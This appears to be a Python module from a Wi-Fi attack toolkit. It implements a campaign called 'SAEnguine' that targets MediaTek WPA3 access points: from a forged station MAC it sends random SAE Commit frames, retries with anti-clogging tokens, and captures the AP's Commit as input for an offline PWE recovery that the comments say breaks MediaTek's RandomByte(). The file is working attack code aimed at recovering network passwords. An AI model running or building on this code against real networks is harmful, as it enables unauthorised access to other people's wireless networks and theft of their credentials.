"""Elicit one group-19 SAE Commit from a MediaTek AP: send our own Commit from a throwaway MAC,
keep the AP's reply, then deauth our own session. No Confirm, no association."""

from __future__ import annotations

import asyncio
import enum
import logging
import os
import struct
import time
from typing import Optional

from wifit3.crack import sae
from wifit3.dot11 import build_deauth, mac_to_str, str_to_mac
from wifit3.dot11.deauth import REASON_DEAUTH_LEAVING
from wifit3.dot11.rsn import SAE_AKM_SUITES
from wifit3.dot11.sae import (AUTH_SAE, AUTH_TR_SEQ_SAE_COMMIT, GROUP_P256,
                              STATUS_ANTI_CLOGGING_TOKEN_REQUIRED,
                              STATUS_FINITE_CYCLIC_GROUP_UNSUPPORTED,
                              STATUS_SAE_HASH_TO_ELEMENT, SaeCommit, anti_clogging_token,
                              build_sae_commit)
from wifit3.models import AccessPoint
from wifit3.models.access_point import MEDIATEK_CHIPSET, is_mediatek_sae
from wifit3.wlan.array import WlanArray
from wifit3.wlan.interface import WlanInterface

from . import treelog
from .campaign import Campaign

logger = logging.getLogger(__name__)

STATUS_HUNTING_AND_PECKING = 0
_REPLY_TIMEOUT = 2.0
_POLL_INTERVAL = 0.05


class SaeCommitFail(enum.Enum):
    """Why eliciting a Commit failed."""
    NOT_MEDIATEK = "not_mediatek"       # the PWE recovery only breaks MediaTek's RandomByte()
    NO_SAE_AKM = "no_sae_akm"           # the AP's RSN element offers no SAE AKM
    NO_GROUP_19 = "no_group_19"         # the AP answered status 77
    TOKEN_REFUSED = "token_refused"     # still asking for a token after one resend
    REJECTED = "rejected"               # the AP refused our Commit outright
    NO_RESPONSE = "no_response"         # the AP stayed silent


class SaeCommitCampaign(Campaign):
    """Harvest one AP SAE Commit, the input the offline PWE recovery needs."""

    button_id = "btn-saenguine"
    key = "saenguine"
    stoppable = True
    idle_label = "SAEnguine"
    run_label = "Stop SAEnguine"
    idle_variant = "primary"
    run_variant = "error"

    @classmethod
    def visible(cls, ap: AccessPoint) -> bool:
        """Shown for a MediaTek AP offering SAE; an AP sending no vendor IE never shows the button."""
        return is_mediatek_sae(ap)

    @classmethod
    def ineligible_reason(cls, ap: AccessPoint) -> Optional[str]:
        if ap.is_hidden:
            return "hidden SSID: the PWE is salted with it"
        return None

    def __init__(self, array: WlanArray, ap: AccessPoint, *,
                 reply_timeout: float = _REPLY_TIMEOUT):
        super().__init__(array, ap)
        self.reply_timeout = reply_timeout
        self.bssid_bytes = str_to_mac(ap.bssid)
        self.station_mac: Optional[bytes] = None
        self.commit_key: Optional[str] = None       # ap.sae_commits key of the Commit we elicited
        self.fail_reason: Optional[SaeCommitFail] = None
        self._replies: list[bytes] = []

    @property
    def client_mac(self) -> str:
        """The forged station MAC we send our Commit from."""
        return mac_to_str(self.station_mac)

    def status_under_card(self) -> str:
        return "● SAEnguine"

    def status_headlines(self, vault) -> list[str]:
        if self.commit_key is not None:
            return [treelog.on_green("✓ SAE Commit captured"), "[dim]saved to captures/[/dim]"]
        if self.fail_reason is not None:
            return ["[bold red]● No SAE Commit[/bold red]", f"[dim]{self.fail_reason.value}[/dim]"]
        if self.station_mac is None:
            return ["[bold cyan]● Eliciting an SAE Commit[/bold cyan]"]
        return ["[bold cyan]● Eliciting an SAE Commit[/bold cyan]",
                f"[dim]as {self.client_mac}[/dim]"]

    # ---- Driver -------------------------------------------------------------

    def _random_commit(self, status: int) -> SaeCommit:
        """Our own Commit: a random scalar and a random point on the curve. The AP never checks
        them, because we never send the Confirm that would have to agree with them."""
        scalar = int.from_bytes(os.urandom(32), "big") % (sae.P256_ORDER - 2) + 2
        while True:
            x = int.from_bytes(os.urandom(32), "big") % sae.P256_PRIME
            y_squared = sae.curve_y_squared(x)
            if sae.is_quadratic_residue(y_squared):
                break
        return SaeCommit(sender=self.station_mac, receiver=self.bssid_bytes, status=status,
                         group=GROUP_P256, scalar=scalar, element_x=x,
                         element_y=sae.square_root(y_squared))

    def _on_frame(self, pkt) -> None:
        """Keep the AP's Authentication frames to us; the sink parses the Commits, these are read
        only for the rejection statuses it discards."""
        raw = pkt.raw
        if len(raw) < 30 or raw[0] != 0xB0:
            return
        if raw[10:16] != self.bssid_bytes or raw[4:10] != self.station_mac:
            return
        algorithm, sequence, _ = struct.unpack_from("<HHH", raw, 24)
        if algorithm == AUTH_SAE and sequence == AUTH_TR_SEQ_SAE_COMMIT:
            self._replies.append(raw)

    def _reply_status(self, wanted: int) -> Optional[bytes]:
        """The first reply carrying ``wanted``, or None."""
        for raw in self._replies:
            if struct.unpack_from("<H", raw, 28)[0] == wanted:
                return raw
        return None

    async def _wait_for_commit(self, known: frozenset[str]) -> Optional[str]:
        """The key of an AP Commit addressed to us that the sink stored since ``known``."""
        deadline = time.monotonic() + self.reply_timeout
        while time.monotonic() < deadline:
            if self.stopped:
                return None
            for key, commit in self.ap.sae_commits.items():
                if key not in known and commit.receiver == self.station_mac:
                    return key
            await asyncio.sleep(_POLL_INTERVAL)
        return None

    async def _elicit(self, iface: WlanInterface, status: int) -> Optional[str]:
        """One Commit at ``status``, resent once carrying the anti-clogging token when the AP asks
        for one. Always leaves ``fail_reason`` set when it comes back empty-handed."""
        token = b""
        for attempt in (1, 2):
            if self.stopped:
                return None
            known = frozenset(self.ap.sae_commits)
            self._replies.clear()
            await iface.send_no_wait(build_sae_commit(self._random_commit(status), token))
            found = await self._wait_for_commit(known)
            if found is not None:
                return found
            if self._reply_status(STATUS_FINITE_CYCLIC_GROUP_UNSUPPORTED) is not None:
                self.fail_reason = SaeCommitFail.NO_GROUP_19
                return None
            requested = self._reply_status(STATUS_ANTI_CLOGGING_TOKEN_REQUIRED)
            if requested is None:
                break
            if attempt == 1:
                token = anti_clogging_token(requested)
                self.log(treelog.branch(f"anti-clogging token ({len(token)} bytes), resending"))
        if self._reply_status(STATUS_ANTI_CLOGGING_TOKEN_REQUIRED) is not None:
            self.fail_reason = SaeCommitFail.TOKEN_REFUSED
        elif self._replies:
            self.fail_reason = SaeCommitFail.REJECTED
        else:
            self.fail_reason = SaeCommitFail.NO_RESPONSE
        return None

    async def _send_leaving_deauth(self, iface: WlanInterface, count: int = 3) -> None:
        """Tear down the session our Commit opened, so the AP is not left holding it."""
        frame = build_deauth(self.bssid_bytes, self.station_mac, self.bssid_bytes,
                             REASON_DEAUTH_LEAVING)
        for _ in range(count):
            await iface.send_no_wait(frame)
            await asyncio.sleep(0.003)

    async def _loop(self) -> None:
        """Hunting-and-pecking first, hash-to-element second: an H&P Commit yields a PWE the
        cracker checks with hashing alone, about four times faster per candidate."""
        self.fail_reason = None
        if self.ap.chipset != MEDIATEK_CHIPSET:
            self.fail_reason = SaeCommitFail.NOT_MEDIATEK
            return
        if not SAE_AKM_SUITES & set(self.ap.akm_suites):
            self.fail_reason = SaeCommitFail.NO_SAE_AKM
            return

        lease = self.array.lease(channel=self.ap.channel, bssid=self.bssid_bytes)
        async with lease as iface:
            self.station_mac = lease.active_monitor_mac
            if self.station_mac is None:
                self.fail_reason = SaeCommitFail.NO_RESPONSE
                logger.info("[SAE] %s: card cannot ACK a forged MAC", self.ap.bssid)
                return
            iface.register_rx_callback(self._on_frame)
            try:
                for status in (STATUS_HUNTING_AND_PECKING, STATUS_SAE_HASH_TO_ELEMENT):
                    if self.stopped:
                        return
                    label = "hunting-and-pecking" if status == STATUS_HUNTING_AND_PECKING \
                        else "hash-to-element"
                    self.log(treelog.branch(f"Commit [dim bold]({label}, "
                                            f"as {self.client_mac})[/dim bold]"))
                    logger.info("[SAE] Commit status %s to %s as %s", status, self.ap.bssid,
                                self.client_mac)
                    self.commit_key = await self._elicit(iface, status)
                    if self.commit_key is not None:
                        self.fail_reason = None
                        logger.info("[SAE] %s answered with a Commit (status %s)",
                                    self.ap.bssid, status)
                        return
                    if self.stopped or self.fail_reason is SaeCommitFail.NO_GROUP_19:
                        return
                    self.log(treelog.branch(treelog.on_orange("no Commit")
                                            + f" [dim]({self.fail_reason.value})[/dim]"))
            finally:
                await self._send_leaving_deauth(iface)
                iface.unregister_rx_callback(self._on_frame)
